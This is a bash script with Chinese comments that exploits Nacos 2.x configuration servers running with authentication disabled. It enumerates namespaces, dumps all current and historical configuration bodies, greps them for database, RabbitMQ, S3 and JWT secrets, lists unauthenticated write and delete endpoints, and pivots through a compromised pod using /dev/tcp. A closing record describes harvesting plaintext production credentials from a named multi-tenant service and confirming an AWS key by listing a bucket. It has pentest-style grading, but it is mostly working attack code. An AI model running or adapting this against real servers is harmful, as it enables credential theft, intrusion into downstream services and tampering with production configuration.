#!/usr/bin/env bash
# Nacos 2.x auth_enabled=false → 匿名枚举命名空间 + 读全量配置正文
# 用法: bash nacos_2x_authoff_config_dump.sh <HOST> [PORT]   # 默认 8848
# 只读为主；写入接口仅列出手法，不默认执行。

set -u
HOST="${1:?usage: $0 <host> [port]}"
PORT="${2:-8848}"
BASE="http://${HOST}:${PORT}"
UA="Nacos-Server"          # 实测 UA=Nacos-Server 与 Mozilla/5.0 结果一致，无需伪装

hr(){ printf '\n===== %s =====\n' "$1"; }

# ---------------------------------------------------------------------------
# Step 0｜无直连路由时：从跳板/Pod 内用 /dev/tcp 手搓 HTTP/1.0
# 很多内网 Nacos 只对同网段开放，可用已拿下的容器（如 apisix/nginx Pod）当跳板：
#   bash -c 'exec 3<>/dev/tcp/10.x.x.x/8848; \
#     printf "GET /nacos/v1/console/server/state HTTP/1.0\r\nHost: 10.x.x.x:8848\r\nUser-Agent: Nacos-Server\r\n\r\n" >&3; \
#     cat <&3'
# 注意 HTTP/1.0 必须带 Host，且响应体前有响应头，取值时按第一个空行切分。
# 需要从跳板回传结果时，用 base64 分段塞进响应头/外带通道，别直接 exec 反弹。
# ---------------------------------------------------------------------------

hr "1) server/state —— 版本 + 鉴权总开关（核心判据）"
curl -s --noproxy '*' -D - "${BASE}/nacos/v1/console/server/state" | head -30
# 期望: 200 application/json
# 2.5.1: {"version":"2.5.1","auth_enabled":"false","auth_admin_request":"false",
#         "startup_mode":"standalone","datasource_platform":"mysql","server_port":8848}
# 2.4.3: {"version":"2.4.3","auth_enabled":"false","auth_admin_request":"false",
#         "datasource_platform":"mysql","startup_mode":"standalone"}
# auth_enabled=false ⇒ 控制台 API 全不鉴权，进入后续步骤。

hr "2) 命名空间枚举"
curl -s --noproxy '*' "${BASE}/nacos/v1/console/namespaces"
# 期望: 200 + [{"namespace":"","configCount":0},{"namespace":"<tenant>","configCount":N},...]
# namespace 字段就是后续 tenant 参数值；configCount 决定值得不值得继续。
# 生产实例常见命名空间：""(public) / production / ansiox / sentinel / seata-server

hr "3) 按命名空间批量导出验证配置列表（含 content 正文）"
# tenant 为空表示 public 命名空间
for NS in "" production ansiox sentinel seata-server; do
  hr "cs/configs tenant='${NS}'"
  curl -s --noproxy '*' \
    "${BASE}/nacos/v1/cs/configs?search=accurate&dataId=&group=&tenant=${NS}&pageNo=1&pageSize=50" \
    | head -c 40000; echo
done
# 期望: {"totalCount":N,"pageItems":[{"dataId":"...","group":"...","content":"..."}]}
# content 是配置原文（YAML/properties/JSON），里面有 DB/MQ/S3/Redis 口令、内部服务地址、
# Sentinel 限流规则等。search=accurate 与 search=blur 在 dataId/group 留空时等效。

hr "4) 精确取单条配置正文（已知 dataId/group 时最省事）"
# curl -s --noproxy '*' "${BASE}/nacos/v1/cs/configs?dataId=<dataId>&group=<group>&tenant=<ns>"

hr "5) 用户体系对照（佐证 auth 关闭）"
curl -s --noproxy '*' "${BASE}/nacos/v1/auth/users?search=accurate&pageNo=1&pageSize=20"
# 期望: 200 {"totalCount":0,"pageItems":[]}
# 注意：totalCount=0 既可能是"无用户"也可能是接口未真正启用；
# 关键判据始终是第 1 步的 auth_enabled=false，不要只凭这一步下结论。

hr "6) 历史配置（挖已删除的旧口令）"
for NS in "" production ansiox; do
  curl -s --noproxy '*' \
    "${BASE}/nacos/v1/cs/history?search=accurate&pageNo=1&pageSize=20&tenant=${NS}"
  echo
done
# 期望: {"totalCount":0,...}；>0 时把 dataId/group/nid 带进
#   /nacos/v1/cs/history?dataId=<id>&group=<group>&tenant=<ns>  取旧版本正文

hr "7) 落盘后的凭据收割（只读）"
# 把各 tenant 的 pageItems[].content 存成文件后统一 grep：
#   grep -nE 'jdbc:|postgresql://|host=|dbname=|password=|passwd|secret|amqps?://|accessKeyId|secretAccessKey|jwtKey|apiKey|accessToken|token=|AKIA' out/*.json
# 命中后按最小动作验活：S3/MinIO 只 list MaxKeys=5；MQ 只 GET 管理 API；DB 只 SELECT。

hr "判读"
cat <<'EOF'
成立（全部满足才算确认）:
  - Step1 200 + JSON，且 "auth_enabled":"false"
  - Step2 200 返回命名空间数组（不是 401/403 登录页）
  - Step3 200 且 pageItems[].content 有真实配置正文（非空串、非 SPA 外壳）
定级参考:
  - 只有 Sentinel 流控/开关类内容 → medium（配置面泄露，无凭据）
  - 生产命名空间含 DB/MQ/对象存储/JWT 明文凭据 → critical（等同多租户生产配置与凭据集中失陷）
不成立 / 需换路径:
  - 401/403 + HTML                    → 已开 auth 或被 nginx/自研反代拦截
  - 404                               → 版本不对：Nacos 3.x 走 /v3/console/server/state
                                        与 /v3/console/cs/config/list
  - 200 但正文是 HTML/JS             → 拿到代理或 CDN 拦截页，加 --noproxy '*' 或换出口
  - namespaces 只有一个空 public     → 实例无业务配置，价值低但风险定性不变
危害升级（需明确授权后再做）:
  - auth_enabled=false 时写接口同样不鉴权：
      POST  /nacos/v1/cs/configs   dataId=&group=&tenant=&content=   （新增/覆盖配置）
      DELETE /nacos/v1/cs/configs  dataId=&group=&tenant=            （删除配置）
    改配置可影响依赖它的服务（限流规则/数据源/开关），属可导致拒绝服务或
    下游凭据替换的高危动作。执行前必须 GET 原 content 全文备份，字节级回滚。
EOF

# ===========================================================================
# 实例 B（critical）：多租户生产命名空间 + 明文凭据
# 目标 10.10.130.93:8848（Nacos 2.4.3），从已控 APISIX Pod 内 /dev/tcp 打，零认证头。
# ① GET /nacos/v1/console/server/state HTTP/1.0
#    → 200 {"version":"2.4.3","auth_enabled":"false","auth_admin_request":"false","datasource_platform":"mysql","startup_mode":"standalone"}
# ② GET /nacos/v1/console/namespaces HTTP/1.0
#    → 200 [{"namespace":"ansiox","configCount":6},{"namespace":"sentinel","configCount":7},
#           {"namespace":"production","configCount":42},{"namespace":"seata-server","configCount":1}]
# ③ GET /nacos/v1/cs/configs?search=accurate&dataId=&group=&pageNo=1&pageSize=5&tenant=production HTTP/1.0
#    → 200 totalCount=42；pageItems[].group 全为同一业务 group（jtp-app），
#      dataId = mms-service / pay-service / tms-service / upms-service / auth-service / edge-service 等
#      → 即该多租户品牌（对外站点 ps.dckjwang.cn / 808Pay 系）全部微服务的生产配置正文。
# ④ 同接口 tenant=ansiox → 200 正文明文（以下均为实际命中字段名，值已脱敏）：
#      spring.datasource.url  : jdbc:postgresql://<aws-rds-proxy-host>:5432/ansiox?host=...
#                               user=ansiox  password=<REDACTED>
#      rabbitmq uri           : amqps://admin:<REDACTED>@b-<uuid>.mq.ap-southeast-1.on.aws:5671
#      s3                     : accessKeyId=AKIA<REDACTED>  secretAccessKey=<REDACTED>  bucket=my-gofly-res
#      centrifugo             : jwtKey=<REDACTED>  apiKey=<REDACTED>
#      xxl-job                : accessToken=default_token   （默认值，未改）
# ⑤ 凭据验活（最小动作）：boto3 list_objects_v2(Bucket='my-gofly-res',MaxKeys=5) → 200 KeyCount=5，
#    返回真实对象键（<前缀>/2025xxxx/*.png 等）→ 凭据有效，配置泄露可落地为下游访问。
# 结论口径：非预期读取多租户生产配置中心 + 明文下游凭据，属 Critical（C:H/I:H）。
# ===========================================================================